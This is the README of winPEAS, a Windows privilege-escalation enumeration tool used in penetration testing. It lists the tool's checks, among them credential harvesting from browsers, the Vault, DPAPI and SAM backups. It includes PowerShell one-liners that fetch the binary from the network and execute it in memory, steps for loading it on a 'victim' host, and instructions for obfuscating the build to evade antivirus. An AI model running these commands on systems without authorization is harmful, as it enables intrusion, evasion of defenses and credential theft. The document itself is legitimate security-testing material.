# Windows Privilege Escalation Awesome Script (.exe)

![](https://github.com/peass-ng/PEASS-ng/raw/master/winPEAS/winPEASexe/images/winpeas.png)

**WinPEAS is a script that search for possible paths to escalate privileges on Windows hosts. The checks are explained on [book.hacktricks.wiki](https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html)**

Check also the **Local Windows Privilege Escalation checklist** from **[book.hacktricks.wiki](https://book.hacktricks.wiki/en/windows-hardening/checklist-windows-privilege-escalation.html)**

[![youtube](https://github.com/peass-ng/PEASS-ng/raw/master/winPEAS/winPEASexe/images/screen.png)](https://youtu.be/66gOwXMnxRI)

## Quick Start

**.Net >= 4.5.2 is required**

Precompiled binaries:
- Download the **[latest obfuscated and not obfuscated versions from here](https://github.com/peass-ng/PEASS-ng/releases/latest)** or **compile it yourself** (read instructions for compilation).

```bash
# Get latest release
$url = "https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEASany_ofs.exe"

# One liner to download and execute winPEASany from memory in a PS shell
$wp=[System.Reflection.Assembly]::Load([byte[]](Invoke-WebRequest "$url" -UseBasicParsing | Select-Object -ExpandProperty Content)); [winPEAS.Program]::Main("")

# The previous cmd in 2 lines
$wp=[System.Reflection.Assembly]::Load([byte[]](Invoke-WebRequest "$url" -UseBasicParsing | Select-Object -ExpandProperty Content));
[winPEAS.Program]::Main("") #Put inside the quotes the winpeas parameters you want to use

# Download to disk and execute (super noisy)
$wc = New-Object System.Net.WebClient
$wc.DownloadFile("https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEASany_ofs.exe", "winPEASany_ofs.exe")
.\winPEASany_ofs.exe

# Load from disk in memory and execute:
$wp = [System.Reflection.Assembly]::Load([byte[]]([IO.File]::ReadAllBytes("D:\Users\victim\winPEAS.exe")));
[winPEAS.Program]::Main("") #Put inside the quotes the winpeas parameters you want to use

# Load from disk in base64 and execute
##Generate winpeas in Base64:
[Convert]::ToBase64String([IO.File]::ReadAllBytes("D:\Users\user\winPEAS.exe")) | Out-File -Encoding ASCII D:\Users\user\winPEAS.txt
##Now upload the B64 string to the victim inside a file or copy it to the clipboard

 ##If you have uploaded the B64 as afile load it with:
$thecontent = Get-Content -Path D:\Users\victim\winPEAS.txt
 ##If you have copied the B64 to the clipboard do:
$thecontent = "aaaaaaaa..." #Where "aaa..." is the winpeas base64 string
##Finally, load binary in memory and execute
$wp = [System.Reflection.Assembly]::Load([Convert]::FromBase64String($thecontent))
[winPEAS.Program]::Main("") #Put inside the quotes the winpeas parameters you want to use

# Loading from file and executing a winpeas obfuscated version
##Load obfuscated version
$wp = [System.Reflection.Assembly]::Load([byte[]]([IO.File]::ReadAllBytes("D:\Users\victim\winPEAS-Obfuscated.exe")));
$wp.EntryPoint #Get the name of the ReflectedType, in obfuscated versions sometimes this is different from "winPEAS.Program"
[<ReflectedType_from_before>]::Main("") #Used the ReflectedType name to execute winpeas
```

## Parameters Examples

```bash
winpeas.exe -h # Get Help
winpeas.exe #run all checks (except for additional slower checks - LOLBAS and linpeas.sh in WSL) (noisy - CTFs)
winpeas.exe systeminfo userinfo #Only systeminfo and userinfo checks executed
winpeas.exe notcolor #Do not color the output
winpeas.exe domain #enumerate also domain information
winpeas.exe wait #wait for user input between tests
winpeas.exe debug #display additional debug information
winpeas.exe log #log output to out.txt instead of standard output
winpeas.exe -vulnpackages #send installed package names/versions to the optional HackTricks online lookup to flag vulnerable packages
winpeas.exe -linpeas=http://127.0.0.1/linpeas.sh #Execute also additional linpeas check (runs linpeas.sh in default WSL distribution) with custom linpeas.sh URL (if not provided, the default URL is: https://raw.githubusercontent.com/peass-ng/PEASS-ng/master/linPEAS/linpeas.sh)
winpeas.exe -lolbas  #Execute also additional LOLBAS search check
```

The `processinfo` checks include a read-only **CMSTP execution review**
(`T1548.002`, `T1218.003`). It reuses the live process snapshot to highlight
Java/shell/Office/browser parents, parent executables in the current user's
profile or temporary directory, and INF arguments in those locations. Parent
creation times are compared to reduce PID-reuse misattribution. Silent/automatic
install switches are noted as context, not treated as suspicious on their own.
Expected local System32/SysWOW64 CMSTP paths receive cached/offline Authenticode
verification;
other paths are not opened for signature inspection. A valid signature does not
establish that the signer is Microsoft, and catalog-only signatures may be
unresolved. Merely observing CMSTP does **not** report a vulnerability.

The review is capped at 4096 snapshot records and 8 CMSTP observations, with
16-KiB command-line and 16-MiB signature-image limits. It reports the current
winPEAS token/UAC context when CMSTP is observed, not the CMSTP process's token.
These are investigation leads, not proof of elevation or effective write access.
Inaccessible/exited processes, other users' profile locations, relative INF
paths, historical activity, INF contents, and child-process integrity are not
assessed. No event logs or files are searched, and CMSTP is never executed.
The [Bitdefender fake-Xeno report](https://www.bitdefender.com/en-us/blog/labs/fake-xeno-roblox-discord-executor)
describes an elevation attempt but does not publish its exact CMSTP mechanism.

The `domain` checks include a bounded, read-only AD CS template review. ESC3 output
correlates published enrollment-agent and on-behalf-of templates with matching
Enroll ACEs for the current token. These are candidate paths, not proof of
effective access: CA-specific publication, enrollment-agent restrictions,
issuance policy, and certificate authentication still need manual verification.

On a domain-joined CA host, the same check reads the local CA type and policy
module `EditFlags` to report whether an Enterprise CA has the
`EDITF_ENABLECHASECLIENTDC` prerequisite for Certighost (CVE-2026-54121).
This is a read-only configuration indicator, **not** a vulnerability or patch
verdict: verify the July 2026 AD CS security update on every Enterprise CA, and
review Machine-template enrollment, DNS-name requirements, and CA network
reachability. Remote CAs are not probed by this local registry check. See
[Microsoft's Certighost guidance](https://techcommunity.microsoft.com/blog/microsoftthreatprotectionblog/detecting-cve-2026-54121-certighost-with-microsoft-defender/4542861).

The device-driver audit also reviews registered kernel-driver services whose image
is named `WinNotify.sys` or `msft.sys`. It reports service state, image path,
SHA-256, file version, and signature details. Only a SHA-256 match to the
[LocalStranger PoC driver](https://github.com/nbs32k/LocalStranger) confirms that
specific image; filename-only matches require manual review. The bounded,
read-only audit does not test the device interface or establish that the driver
can be loaded or exploited by the current user. It does not assess current
vulnerable-driver blocklist enforcement.

The Services Information check also reviews the Steam Client Service, when present.
It reports its account and available file version, then checks the registered Steam client
installation and `legacycompat` paths for write-related ACL entries matching
the current token's SIDs (not an effective-access test) and notes
`servicecall_*` artifacts and the secure-desktop `InputEnabled` setting. This is
read-only, bounded reconnaissance for the [Steam install-script and ModuleManager
research](https://atredis.com/blog/2026/10/28/turning-the-valve); write-related ACL entries
or authorization settings do not prove that a particular Steam build is vulnerable.
No affected/fixed version range was published, so update Steam and verify the
service-controlled paths rather than treating the reported version as a verdict.

## Basic information

The goal of this project is to search for possible **Privilege Escalation Paths** in Windows environments.

New in this version:
- Detect potential GPO abuse by flagging writable SYSVOL paths for GPOs applied to the current host and by highlighting membership in the "Group Policy Creator Owners" group.

- Flag installed OEM utilities such as ASUS DriverHub, MSI Center, Acer Control Centre and Razer Synapse 4, highlighting writable updater folders and world-accessible pipes tied to recent CVEs.

It should take only a **few seconds** to execute almost all the checks and **some seconds/minutes during the lasts checks searching for known filenames** that could contain passwords (the time depened on the number of files in your home folder). By default only **some** filenames that could contain credentials are searched, you can use the **searchall** parameter to search all the list (this could will add some minutes).

The tool is based on **[SeatBelt](https://github.com/GhostPack/Seatbelt)**.


## Where are my COLORS?!?!?!

The **ouput will be colored** using **ansi** colors. If you are executing `winpeas.exe` **from a Windows console**, you need to set a registry value to see the colors (and open a new CMD):
```
REG ADD HKCU\Console /v VirtualTerminalLevel /t REG_DWORD /d 1
```

Below you have some indications about what does each color means exacty, but keep in mind that **Red** is for something interesting (from a pentester perspective) and **Green** is something well configured (from a defender perspective).

![](https://github.com/peass-ng/PEASS-ng/raw/master/winPEAS/winPEASexe/images/colors.png)

## Instructions to compile you own obfuscated version

<details>
  <summary>Details</summary>

In order to compile an **ofuscated version** of Winpeas and bypass some AVs you need to ** install dotfuscator ** in *VisualStudio*.

To install it *open VisualStudio --> Go to Search (CTRL+Q) --> Write "dotfuscator"* and just follow the instructions to install it.

To use **dotfuscator** you will need to **create an account** *(they will send you an email to the address you set during registration*).

Once you have installed and activated it you need to:
1. **Compile** winpeas in VisualStudio
2. **Open dotfuscator** app
3. **Open** in dotfuscator **winPEAS.exe compiled**
4. Click on **Build**
5. The **single, minimized and obfuscated binary** will appear in a **folder called Dotfuscator inside the folder were winPEAS.exe** and the DLL were (this location will be saved by dotfuscator and by default all the following builds will appear in this folder).

**I'm sorry that all of this is necessary but is worth it. Dotfuscator minimizes a bit the size of the executable and obfuscates the code**.

![](https://raw.githubusercontent.com/peass-ng/PEASS-ng/master/winPEAS/winPEASexe/images/dotfuscator.PNG)

**IMPORTANT**: Note that Defender will higly probable delete the winpeas iintial unobfuscated version, so you need to set as expections the origin folder of Winpeas and the folder were the obfuscated version will be saved:
![](https://user-images.githubusercontent.com/1741662/148418852-e7ffee6a-c270-4e26-bf38-bb8977b3ad9c.png)
</details>

## Checks

<details>
  <summary>Details</summary>

- **System Information**
  - [x] Basic System info information
  - [x] Use embedded definitions to flag known exploitable vulnerabilities for the running Windows version (version-based)
  - [x] Read-only Cloud Files minifilter CVE-2024-30085 assessment (Microsoft fixed OS build and Server 2022 hotpatch baseline, `cldflt.sys` version/signature, and `CldFlt` registration/state). A driver file alone is not a vulnerability finding; ambiguous hotpatch or missing UBR remains unknown. LSA protection is reported separately.
  - [x] Passive Print Spooler CVE-2022-38028/GooseEgg exposure assessment (OS fixed build, update supersedence, Spooler state/configuration, and registry ACL)
  - [x] Passive Storage VSP/vSMB CVE-2025-59517 and CVE-2025-64673 assessment (OS/driver fixed build, update inventory, Virtual Machine Platform, `storvsp` registration, signature, and `STORVSP` device link)
  - [x] Passive UAS storage driver CVE-2026-68839 exposure assessment (product-specific fixed build, `uaspstor.sys` version/signature/hash, and `UASPStor` service registration; no SCSI requests)
  - [x] Passive Windows Installer CVE-2025-27727 build and artifact assessment (`msi.dll`, `TempPackages`, `Installer\Folders`, and `C:\Config.Msi` ACL/rollback state)
  - [x] Passive CrossDevice dangling COM CVE-2026-66804 assessment (fixed build, 32/64-bit registration, writable DLL path, SYSTEM COM host, and user-executable `CreateObjectTask`)
  - [x] Read-only InstallService plugin-map indicator for CVE-2026-50343 (reports existing non-built-in mappings to the CrossDevice COM class; does not claim exploitability)
  - [x] Enumerate Microsoft updates
  - [x] PS, Audit, WEF and LAPS Settings
  - [x] LSA protection
  - [x] CLFS logfile authentication mitigation status
  - [x] Credential Guard
  - [x] Hardware and DMA security (Kernel DMA Protection, Device Guard DMA/IOMMU capability, UEFI/Secure Boot, VBS, BitLocker protectors and external DMA-capable interfaces)
  - [x] WDigest
  - [x] Number of cached cred
  - [x] Environment Variables
  - [x] Internet Settings
  - [x] Current drives information
  - [x] AV
  - [x] Windows Defender
  - [x] UAC configuration
  - [x] Read-only review of the current user's `ms-settings\Shell\Open\command` override (fodhelper UAC-bypass candidate), showing its command, `DelegateExecute`, and current token/UAC context. This is not proof of elevation; a filtered local administrator token is normally required.
  - [x] NTLM Settings
  - [x] Local Group Policy
  - [x] Applocker Configuration & bypass suggestions
  - [x] Printers
  - [x] Named Pipes
  - [x] Named Pipe ACL abuse candidates
  - [x] AMSI Providers
  - [x] SysMon
  - [x] .NET Versions

- **Users Information**
  - [x] Users information
  - [x] Current token integrity/elevation, group state, and token-manipulation privileges
  - [x] Clipboard text
  - [x] Current logged users
  - [x] RDP sessions
  - [x] Ever logged users
  - [x] Autologin credentials
  - [x] Home folders
  - [x] Password policies
  - [x] Local User details
  - [x] Logon Sessions

- **Processes Information**
  - [x] Interesting processes (non Microsoft)
  - [x] Privileged/service process token identities, logon sessions, integrity levels, service associations, and read-only token-access probes

- **Services Information**
  - [x] Interesting services (non Microsoft) information
  - [x] Modifiable services
  - [x] Writable service registry binpath
  - [x] Writable DLLs loaded by enabled LocalSystem services
  - [x] Writable LocalSystem service recovery command targets
  - [x] PATH Dll Hijacking

Process-token and service-access results are local, read-only review leads. Token access does not guarantee successful impersonation, and remote service binary-path replacement requires independent remote SCM permissions.

- **Applications Information**
  - [x] Current Active Window
  - [x] Installed software
  - [x] Optional online installed-package vulnerability lookup via HackTricks (`-vulnpackages` or `all`)
  - [x] AutoRuns
  - [x] Scheduled tasks
  - [x] Microsoft Recall PolicyConfiguration task exposure (CVE-2025-60710 / CVE-2026-20941)
  - [x] Writable execution targets in enabled SYSTEM scheduled tasks
  - [x] Device drivers

- **Network Information**
  - [x] Current net shares
  - [x] Mapped drives (WMI)
  - [x] hosts file
  - [x] Network Interfaces
  - [x] Listening ports
  - [x] Firewall rules
  - [x] DNS Cache (limit 70)
  - [x] WinINet, WinHTTP, policy and environment HTTP proxy settings (including ZDI-26-708 exposure indicators)
  - [x] Internet connectivity probes
  - [x] Optional external hostname resolution check

- **Cloud Metadata Enumeration**
  - [x] AWS Metadata
  - [x] GCP Metadata
  - [x] Azure Metadata

- **Windows Credentials**
  - [x] Windows Vault
  - [x] Credential Manager
  - [x] Saved RDP settings
  - [x] Passive sethc.exe/Utilman.exe integrity checks and RDP/NLA exposure context
  - [x] Recently run commands
  - [x] Default PS transcripts files
  - [x] DPAPI Masterkeys
  - [x] DPAPI Credential files
  - [x] Remote Desktop Connection Manager credentials
  - [x] Kerberos Tickets
  - [x] Wifi
  - [x] AppCmd.exe
  - [x] SSClient.exe
  - [x] SCCM
  - [x] Cached SCCM Network Access Account credential policies
  - [x] Security Package Credentials
  - [x] AlwaysInstallElevated
  - [x] WSUS (HTTP downgrade + CVE-2025-59287 exposure)

- **Browser Information**
  - [x] Firefox DBs
  - [x] Credentials in firefox history
  - [x] Chrome DBs
  - [x] Credentials in chrome history
  - [x] Current IE tabs
  - [x] Credentials in IE history
  - [x] IE Favorites
  - [x] Extracting saved passwords for: Firefox, Chrome, Opera, Brave

- **Interesting Files and registry**
  - [x] Putty sessions
  - [x] Putty SSH host keys
  - [x] SuperPutty info
  - [x] Office365 endpoints synced by OneDrive
  - [x] SSH Keys inside registry
  - [x] Cloud credentials
  - [x] Check for unattended files
  - [x] Check for SAM & SYSTEM backups
  - [x] Check for exposed SAM, SECURITY and SYSTEM hives in live ACLs, backups and shadow copies
  - [x] Check for cached GPP Passwords
  - [x] Check for and extract creds from McAffe SiteList.xml files
  - [x] Possible registries with credentials
  - [x] Possible credentials files in users homes
  - [x] Possible password files inside the Recycle bin
  - [x] Possible files containing credentials (this take some minutes)
  - [x] User documents (limit 100)
  - [x] Oracle SQL Developer config files check
  - [x] Slack files search
  - [x] Outlook downloads
  - [x] Machine and user certificate files
  - [x] Office most recent documents
  - [x] Hidden files and folders
  - [x] Executable files in non-default folders with write permissions
  - [x] WSL check

- **Events Information**
  - [x] Logon + Explicit Logon Events
  - [x] Process Creation Events
  - [x] PowerShell Events
  - [x] Power On/Off Events

- **Additional (slower) checks**
  - [x] LOLBAS search
  - [x] run **[linpeas.sh](https://raw.githubusercontent.com/peass-ng/PEASS-ng/master/linPEAS/linpeas.sh)** in default WSL distribution

</details>

## TODO
- Add more checks

If you want to help with any of this, you can do it using **[github issues](https://github.com/peass-ng/PEASS-ng/issues)** or you can submit a pull request.

If you find any issue, please report it using **[github issues](https://github.com/peass-ng/PEASS-ng/issues)**.

**WinPEAS** is being **updated** every time I find something that could be useful to escalate privileges.

## Advisory

All the scripts/binaries of the PEAS Suite should be used for authorized penetration testing and/or educational purposes only. Any misuse of this software will not be the responsibility of the author or of any other collaborator. Use it at your own networks and/or with the network owner's permission.
